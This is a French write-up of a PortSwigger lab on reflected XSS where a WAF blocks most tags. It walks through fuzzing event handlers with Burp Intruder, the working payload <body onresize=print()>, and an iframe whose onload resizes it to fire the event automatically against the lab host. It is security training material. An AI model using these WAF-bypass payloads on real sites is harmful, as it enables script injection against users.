---
icon: code
---

# XSS réfléchi dans le HTML avec balises bloquées

### Reflected XSS into HTML context with most tags and attributes blocked

{% embed url="https://portswigger.net/web-security/cross-site-scripting/contexts/lab-html-context-with-most-tags-and-attributes-blocked" %}

Ce lab contient une vulnérabilité XSS réfléchie dans la fonctionnalité de recherche, mais un pare-feu applicatif (WAF) bloque les vecteurs XSS les plus courants.\
Pour résoudre le lab, il faut contourner le WAF et déclencher la fonction `print()`.

* En essayant des payloads classiques comme `<h1>test</h1>`, `<img` ou `<script` la réponse est : « Tag is not allowed ».

```html
<h1>test</h1>
<img
<script
...
```

<figure><img src="../../.gitbook/assets/{FDEFD10E-15D9-4AA6-A8D8-994D16FE6FB8}.png" alt=""><figcaption></figcaption></figure>

* J’ai intercepté la page avec Burp Suite et lancé un envoi via Intruder.

<figure><img src="../../.gitbook/assets/{B68E8A9C-1169-47D0-A82D-D0A7D50DF3C8}.png" alt=""><figcaption></figcaption></figure>

J’ai copié dans la cheat-sheet de portswigger les types d’attributs événementiels (event handlers) et testé plusieurs d’entre eux.

<figure><img src="../../.gitbook/assets/{EDCFB912-406E-4722-9A0E-22D04169E2B8}.png" alt=""><figcaption></figcaption></figure>

* J’obtiens une réponse HTTP 200 pour le paramètre `search` (pas d’erreur renvoyée dans le body).

<figure><img src="../../.gitbook/assets/{683E13E5-91F9-43CB-A820-ED7531B53CCA}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/{88432B46-F621-4EB3-9F05-27A494541B3E}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/{6F04B0B4-2A6A-4B65-8C1A-D83E047EABCB}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/{ACB2C322-734E-46DE-82D1-9FFD265ADDEE}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/{80BCDCAA-7280-48E9-B741-DAEA11C77277}.png" alt=""><figcaption></figcaption></figure>

```
<body test=1>
```

<figure><img src="../../.gitbook/assets/{3C54AE6F-BB39-40F9-9EBA-2A330CD5CE85}.png" alt=""><figcaption></figcaption></figure>

* J’ai filtré/essayé plusieurs attributs d’événements et je me suis focalisé sur `onresize`.

```javascript
<body onresize=alert(0)>
```

Payload testé et exploitation :

* Injection directe : `<body onresize=alert(0)>` — en redimensionnant (zoom molette) l’alerte apparaît.

<figure><img src="../../.gitbook/assets/{1D3850E3-B9F1-4B5B-8B33-8E81B9D72F93}.png" alt=""><figcaption></figcaption></figure>

Objectif final : appeler `print()` au lieu de `alert()` :

```javascript
<body onresize=print()>
```

<figure><img src="../../.gitbook/assets/{AEF30A82-BE9C-4936-8F00-A31186A9E76D}.png" alt=""><figcaption></figcaption></figure>

URL exploit envoyée à la victime :

```javascript
https://0a8500230379f8e980d8032300850075.web-security-academy.net/?search=
```

Livraison via iframe et déclenchement automatique :

* Pour forcer l’événement `onresize` au chargement dans l’iframe, on modifie la largeur de l’iframe depuis son attribut `onload` :

{% code overflow="wrap" %}
```javascript
<iframe src="https://0a8500230379f8e980d8032300850075.web-security-academy.net/?search=<body+onresize%3Dprint()>"</iframe>
```
{% endcode %}

<figure><img src="../../.gitbook/assets/{FF3EE0E1-7039-49F7-BA80-331D36E8E7AD}.png" alt=""><figcaption></figcaption></figure>

et version avec ajustement width au chargement :

{% code overflow="wrap" %}
```javascript
<iframe id="myframe" src="https://0a8500230379f8e980d8032300850075.web-security-academy.net/?search=<body+onresize%3Dprint()>" onload=this.style.width='100px'></iframe>
```
{% endcode %}

<figure><img src="../../.gitbook/assets/{928F5094-88FF-4997-BF4E-64828C5932D1}.png" alt=""><figcaption></figcaption></figure>

Résumé : contournement du WAF en injectant un attribut d’événement autorisé (`onresize`) qui appelle `print()`, puis livraison via iframe avec `onload` qui change la taille pour déclencher `onresize`.
